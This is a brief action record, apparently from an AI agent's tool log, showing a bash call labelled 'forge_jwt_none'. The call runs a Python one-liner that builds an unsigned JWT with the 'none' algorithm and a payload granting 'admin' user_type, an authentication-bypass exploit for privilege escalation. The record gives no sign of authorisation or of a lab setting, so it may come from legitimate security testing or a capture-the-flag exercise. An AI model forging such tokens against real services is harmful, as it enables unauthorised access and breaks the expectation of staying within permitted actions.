# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 -c \"import base64,json\ndef b64(b): return base64.urlsafe_b64encode(b).rstrip(b'=').decode()\nh=b64(json.dumps({'alg':'none','typ':'JWT'},separators=(',',':')).encode())\np=b64(json.dumps({'username':'test','user_id':10032,'user_type':'admin'},separators=(',',':')).encode())\nprint(f'{h}.{p}.')\"","timeout":15},"identifier":"forge_jwt_none"}
```

